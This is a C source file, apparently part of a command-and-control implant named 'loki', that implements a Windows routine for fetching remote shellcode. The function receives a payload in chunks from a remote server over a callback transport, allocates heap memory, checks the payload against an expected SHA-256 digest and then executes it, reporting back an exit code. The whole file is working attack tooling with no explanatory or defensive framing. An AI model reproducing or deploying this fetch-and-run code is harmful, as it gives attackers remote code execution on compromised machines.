#include "loki/shellcode.h"

#include "loki/chunk.h"
#include "loki/protocol.h"
#include "loki/sha256.h"
#include "loki_config.h"

#include <windows.h>

#include <string.h>

#define LOKI_SHELLCODE_ERROR_NONE 0U
#define LOKI_SHELLCODE_ERROR_SIZE 1U
#define LOKI_SHELLCODE_ERROR_ALLOCATE 2U
#define LOKI_SHELLCODE_ERROR_PROTOCOL 3U
#define LOKI_SHELLCODE_ERROR_INTEGRITY 4U

static bool digest_equal(const uint8_t *left, const uint8_t *right, size_t length)
{
    uint8_t difference = 0U;
    size_t index;
    for (index = 0U; index < length; ++index) {
        difference |= (uint8_t)(left[index] ^ right[index]);
    }
    return difference == 0U;
}

bool loki_shellcode_fetch_and_run(loki_transport *transport,
                                   const uint8_t callback_uuid[LOKI_UUID_SIZE],
                                   const loki_task *task,
                                   uint8_t *frame,
                                   size_t frame_capacity,
                                   uint8_t *response,
                                   size_t response_capacity,
                                   uint8_t digest[LOKI_SHA256_SIZE],
                                   uint32_t *exit_code,
                                   uint32_t *error_code)
{
    uint8_t *code = NULL;
    loki_sha256 hash;
    uint64_t total_chunks64;
    uint32_t total_chunks;
    uint32_t chunk_number;
    uint64_t received = 0U;
    bool hash_ready = false;
    bool success = false;

    if (transport == NULL || callback_uuid == NULL || task == NULL ||
        frame == NULL || response == NULL || digest == NULL ||
        exit_code == NULL || error_code == NULL) {
        return false;
    }
    *exit_code = 0U;
    *error_code = LOKI_SHELLCODE_ERROR_NONE;
    if (task->expected_size == 0U ||
        task->expected_size > (uint64_t)((size_t)-1)) {
        *error_code = LOKI_SHELLCODE_ERROR_SIZE;
        return false;
    }
    total_chunks64 = task->expected_size / LOKI_CHUNK_SIZE +
                     (task->expected_size % LOKI_CHUNK_SIZE != 0U ? 1U : 0U);
    if (total_chunks64 == 0U || total_chunks64 > 0xffffffffULL) {
        *error_code = LOKI_SHELLCODE_ERROR_SIZE;
        return false;
    }
    total_chunks = (uint32_t)total_chunks64;
    code = (uint8_t *)HeapAlloc(GetProcessHeap(), 0U,
                                (SIZE_T)task->expected_size);
    if (code == NULL) {
        *error_code = LOKI_SHELLCODE_ERROR_ALLOCATE;
        return false;
    }
    ZeroMemory(&hash, sizeof(hash));
    if (!loki_sha256_init(&hash)) {
        *error_code = LOKI_SHELLCODE_ERROR_INTEGRITY;
        goto cleanup;
    }
    hash_ready = true;
    for (chunk_number = 1U; ; ++chunk_number) {
        uint32_t response_total = 0U;
        const uint8_t *chunk_data = NULL;
        uint16_t chunk_length = 0U;
        if (!loki_chunk_receive(transport, callback_uuid, task, chunk_number,
                                 frame, frame_capacity, response,
                                 response_capacity, &response_total,
                                 &chunk_data, &chunk_length) ||
            response_total != total_chunks ||
            received + chunk_length > task->expected_size ||
            (chunk_number < total_chunks &&
             chunk_length != LOKI_CHUNK_SIZE)) {
            *error_code = LOKI_SHELLCODE_ERROR_PROTOCOL;
            goto cleanup;
        }
        memcpy(code + (size_t)received, chunk_data, chunk_length);
        if (!loki_sha256_update(&hash, chunk_data, chunk_length)) {
            *error_code = LOKI_SHELLCODE_ERROR_INTEGRITY;
            goto cleanup;
        }
        received += chunk_length;
        if (chunk_number == total_chunks) {
            break;
        }
    }
    if (received != task->expected_size ||
        !loki_sha256_final(&hash, digest) ||
        !digest_equal(digest, task->expected_sha256, LOKI_SHA256_SIZE)) {
        *error_code = LOKI_SHELLCODE_ERROR_INTEGRITY;
        goto cleanup;
    }
    if (!loki_shellcode_run_buffer(code, (size_t)task->expected_size,
                                    exit_code, error_code)) {
        goto cleanup;
    }
    success = true;

cleanup:
    if (hash_ready) {
        loki_sha256_destroy(&hash);
    }
    if (code != NULL) {
        SecureZeroMemory(code, (SIZE_T)task->expected_size);
        HeapFree(GetProcessHeap(), 0U, code);
    }
    return success;
}